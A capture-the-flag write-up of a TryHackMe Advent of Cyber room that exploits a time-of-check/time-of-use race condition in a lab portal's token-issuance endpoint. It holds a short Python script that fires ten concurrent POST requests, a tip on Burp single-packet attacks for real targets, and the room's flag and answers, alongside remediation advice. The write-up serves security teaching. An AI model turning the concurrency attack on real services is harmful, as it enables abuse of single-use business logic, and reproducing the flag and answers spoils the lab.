# THM - Wareville Incident Review Portal (Race Condition)

> [!NOTE]
> **Key Takeaway**
>
> Exploited a **Time-of-Check to Time-of-Use (TOCTOU) race condition** in the Wareville Incident Review Portal's token-issuance endpoint (`POST /api/reports/12/issue-token`). By sending 10 concurrent HTTP `POST` requests via Python's `ThreadPoolExecutor`, multiple requests passed the backend's state check before the report was marked as processedâ€”generating duplicate valid investigation tokens and revealing the flag <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{one_token_too_many}</code></details>. **AI can recommend an action, but the backend must enforce security rules atomically under concurrency.**

---

## Overview & Attack Chain

- **Platform / Context:** TryHackMe â€” Advent of Cyber (Wareville Incident Review Portal / GET Bandits)
- **Target Endpoint:** `POST http://<MACHINE_IP>/api/reports/12/issue-token`
- **Primary Vulnerability:** Race Condition (TOCTOU) in state-changing backend logic
- **Root Cause:** Missing concurrency control between checking token state and marking the report as processed (not the AI classifier)
- **Flag:** <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{one_token_too_many}</code></details>

```mermaid
sequenceDiagram
    participant Attacker as Attacker (Python ThreadPool)
    participant Backend as Portal Backend
    participant DB as State / Database

    Note over Attacker,DB: 10 Concurrent POST /api/reports/12/issue-token
    Attacker->>Backend: Request 1
    Attacker->>Backend: Request 2
    Backend->>DB: Req 1: Has token? (No)
    Backend->>DB: Req 2: Has token? (No â€” not updated yet!)
    Backend->>DB: Req 1: Generate token & mark processed
    Backend->>DB: Req 2: Generate duplicate token & mark processed
    Backend-->>Attacker: Req 1: 200 OK (Token A)
    Backend-->>Attacker: Req 2: 200 OK (Token B â€” Race Condition!)
```

---

## What Is a Race Condition?

A **race condition** occurs when multiple concurrent requests access and modify the same shared backend resource before the application finishes updating its state.

In web applications, this typically manifests as a **check-act-update (TOCTOU)** window:
1. **Check** whether the report already has an investigation token.
2. **Act** â€” generate the investigation token.
3. **Update** â€” mark the report as processed.

Each step looks valid in isolation and behaves safely when requests arrive sequentially. However, if multiple requests arrive within the narrow **timing** window between Step 1 and Step 3, every request reads the stale "not processed" state and passes validationâ€”allowing a single-use action to execute multiple times.

> [!NOTE]
> **Analogy (The Last Christmas Cookie)**
>
> Two elves try to claim the last cookie at the exact same instant. Both check "Is the cookie available?" before the first claim is recorded. Both receive "Yes" and both are told they claimed the same cookie.

---

## Step-by-Step Walkthrough

### 1. Explore the Portal & Verify Sequential Behavior
1. Open `http://<MACHINE_IP>/` in the browser.
2. Observe Report `#12`, classified by the AI-assisted reviewer:
   - **Risk level:** High
   - **Recommendation:** Issue investigation token
   - **Reason:** Multiple failed login attempts from an unknown IP during the Christmas outage.
3. Click **Issue Investigation Token** once â†’ status changes from `Token issued: No` to `Token issued: Yes`.
4. Click **Issue Investigation Token** a second time â†’ backend rejects the duplicate request. This confirms the business rule works under **sequential** requests.
5. Click **Reset Lab** to clear the issued token and restore the initial state before concurrency testing.

### 2. Identify the Sensitive Request
Clicking **Issue Investigation Token** triggers a state-changing HTTP request:

```http
POST /api/reports/12/issue-token HTTP/1.1
Host: <MACHINE_IP>
```

- **`POST`**: Instructs the server to perform a state-modifying action.
- **`/api/reports/12/issue-token`**: Token-generation endpoint for report ID `12`.

### 3. Send Concurrent Requests (Exploitation)
Use Python's `concurrent.futures.ThreadPoolExecutor` to fire 10 `POST` requests simultaneously so multiple threads hit the validation check before the state update completes:

```python
import concurrent.futures
import requests

URL = "http://MACHINE_IP/api/reports/12/issue-token"

def issue_token():
    response = requests.post(URL)
    return response.json()

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    results = list(executor.map(lambda _: issue_token(), range(10)))

for result in results:
    print(result)
```

### 4. Inspect Results & Retrieve the Flag
- Refresh the Wareville Incident Review Portal and check the **Token History** table.
- **Expected behavior:** Exactly **one** valid investigation token issued; all other concurrent requests rejected.
- **Actual behavior:** Multiple valid investigation tokens are generated for Report `#12`, confirming the race condition and revealing the flag: <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{one_token_too_many}</code></details>.

---

## AI Recommendation vs. Backend Enforcement

A critical architectural lesson from this room is separating **decision support** from **security enforcement**:

- **AI = Support (Advisory Only):** Analyses the report, classifies risk, summarises, explains, and recommends issuing a token. The AI classifier was **not** the root cause of the vulnerability.
- **Backend = Enforcement (Authoritative):** Must validate rules, check state, enforce the one-token-per-report policy atomically, lock/update state, and reject duplicates.

![THM - Wareville Incident Review Portal (AI vs Backend Enforcement)](../assets/thm-wareville-incident-review-portal-ai-vs-backend-enforcement.jpg)

---

## Risk Classification (OWASP / CWE)

- **OWASP Top 10 (2021):**
  - **A04:2021 â€“ Insecure Design:** Missing concurrency controls around single-use business logic invariants.
  - **A01:2021 â€“ Broken Access Control:** Enforcement bypass allowing unauthorized duplicate token issuance.
- **CWEs:**
  - `CWE-362` â€” Concurrent Execution using Shared Resource with Improper Synchronization ('Race Condition')
  - `CWE-367` â€” Time-of-check Time-of-use (TOCTOU) Race Condition
  - `CWE-840` â€” Business Logic Errors

---

## Remediation & Defensive Controls

To enforce *"One report = one valid token"* safely under concurrent traffic:

| Control | How It Prevents the Race Condition |
|---|---|
| **Atomic Operations** | Combine state check and state update into a single indivisible operation (e.g., conditional update `UPDATE reports SET token_issued = 1 WHERE id = 12 AND token_issued = 0` and checking affected row count). |
| **Database Locking** | Acquire a row-level lock (`SELECT ... FOR UPDATE`) inside a transaction so concurrent requests serialize rather than read stale state. |
| **Transactions & Uniqueness Constraints** | Enforce a `UNIQUE(report_id)` constraint on the tokens table at the database layer so duplicate inserts fail even if application logic races. |
| **Idempotency Controls** | Require idempotency keys on state-changing `POST` endpoints so repeated logical operations return the original result rather than minting new resources. |

> [!TIP]
> **Real-World Testing Tip (Beyond the Lab)**
>
> While Python `ThreadPoolExecutor` works well on local/lab networks, real-world web targets often have tighter timing windows due to network jitter. In bug bounties and pentests, use **Burp Repeater's "Send group in parallel (single-packet attack)"** (HTTP/2) or **Turbo Intruder** (`gate` synchronization) to synchronize the final bytes of multiple requests so they arrive at the server in the same TCP packet.

---

## Room Questions & Answers

<details>
<summary><strong>Answer Summary (Click to Expand)</strong></summary>

| Question | Answer |
|---|---|
| What type of vulnerability can happen when multiple requests interact with the same resource at nearly the same time? | `Race condition` |
| What makes a race condition possible when several requests reach the same resource before the backend updates its state? | `Timing` |
| How many investigation tokens should one report generate? | `One` |
| What HTTP method is used to issue the token? | `POST` |
| Is the AI classifier the root cause of this vulnerability (yea/nay)? | `Nay` |
| What flag is revealed after you generate multiple investigation tokens for the same report? | <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{one_token_too_many}</code></details> |

</details>

---

## Mission Debrief

### What Worked â€” Clean Race Condition Execution
After resetting the lab, the concurrent Python script sent parallel `POST` requests to `/api/reports/12/issue-token`, directly demonstrating the **check-then-act (TOCTOU)** race condition in the business logic and proving that more than one investigation token can be issued per report.

**Flow:**
1. Reset lab state (`Reset Lab` â†’ verify `Token issued: No`)
2. Run concurrent `POST` script (`ThreadPoolExecutor`)
3. Parallel `issue-token` requests hit the validation window simultaneously â†’ duplicate tokens issued

### Friction Point â€” Stale State & `HTTP 409 Conflict`
The first script run (at `716s`) was rejected with **`409 Conflict`**, indicating the report already held an investigation token from the earlier single-click verification test. Because the backend state was not clean, the responses reflected existing-token rejections rather than concurrency behavior.

**Flow:**
1. Single-click token issued earlier during sequential testing
2. Concurrent script executed against the already-processed report
3. `409 Conflict` rejections returned â†’ no concurrency evidence captured

> [!TIP]
> **Testing Discipline: Reset State Before Every Race Test**
>
> Always click **Reset Lab** (or verify clean target preconditions) and confirm the existing token is cleared before launching a concurrency script. Validating preconditions ensures that observed `200`/`409` responses are attributable to the **race condition** rather than leftover state.

---

## Sources & Further Reading

- **PortSwigger Web Security Academy â€” Race Conditions:** [Race conditions (Limit overrun & single-packet attack)](https://portswigger.net/web-security/race-conditions)
- **PortSwigger Research (James Kettle):** [Smashing the state machine: the true potential of web race conditions](https://portswigger.net/research/smashing-the-state-machine)
- **MITRE CWE-362:** [Concurrent Execution using Shared Resource with Improper Synchronization ('Race Condition')](https://cwe.mitre.org/data/definitions/362.html)
- **MITRE CWE-367:** [Time-of-check Time-of-use (TOCTOU) Race Condition](https://cwe.mitre.org/data/definitions/367.html)
- **OWASP Top 10 (2021):** [A04:2021 â€“ Insecure Design](https://owasp.org/Top10/A04_2021-Insecure_Design/)
- **MDN Web Docs â€” HTTP Status Codes:** [409 Conflict](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Status/409)

---

## Recommended Next Rooms
- [Web Application Basics](https://tryhackme.com/room/webapplicationbasics)
- [OWASP Juice Shop](https://tryhackme.com/room/owaspjuiceshop)